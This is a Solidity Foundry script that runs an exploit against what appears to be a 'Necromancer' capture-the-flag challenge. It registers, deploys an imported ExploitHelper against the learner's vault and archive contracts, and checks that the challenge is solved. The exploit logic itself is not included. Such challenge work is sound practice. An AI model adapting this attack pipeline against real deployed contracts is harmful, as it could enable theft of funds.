// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Script.sol";
import "forge-std/console.sol";
import "../src/Solve.sol";

interface INecromancerChallenge {
    function register() external;
    function solve() external returns (address learner, bool solved, bytes32 hash);
    function isSolved() external view returns (bool);
    function vaultByLearner(address learner) external view returns (address);
    function packedByLearner(address learner) external view returns (address);
    function archiveByLearner(address learner) external view returns (address);
    function deskByLearner(address learner) external view returns (address);
}

contract Solve is Script {
    function run() external {
        uint256 pk           = vm.envUint("PRIVATE_KEY");
        address challengeAddr = vm.envAddress("CONTRACT_ADDRESS");
        address attacker     = vm.addr(pk);

        INecromancerChallenge challenge = INecromancerChallenge(challengeAddr);

        console.log("=== Pre-attack state ===");
        console.log("attacker:", attacker);
        console.log("isSolved:", challenge.isSolved());

        vm.startBroadcast(pk);

        // ── Step 1: Register ──────────────────────────────────────────────────
        challenge.register();

        // ── Step 2: Deploy helper and run pipeline ────────────────────────────
        ExploitHelper helper = new ExploitHelper(
            challenge.vaultByLearner(attacker),
            challenge.packedByLearner(attacker),
            challenge.archiveByLearner(attacker),
            challenge.deskByLearner(attacker)
        );
        helper.run();

        // ── Step 3: Solve ─────────────────────────────────────────────────────
        challenge.solve();

        vm.stopBroadcast();

        console.log("=== Post-attack state ===");
        console.log("isSolved:", challenge.isSolved());

        require(challenge.isSolved(), "Exploit failed: isSolved() still false");
        console.log("SUCCESS: challenge solved");
    }
}
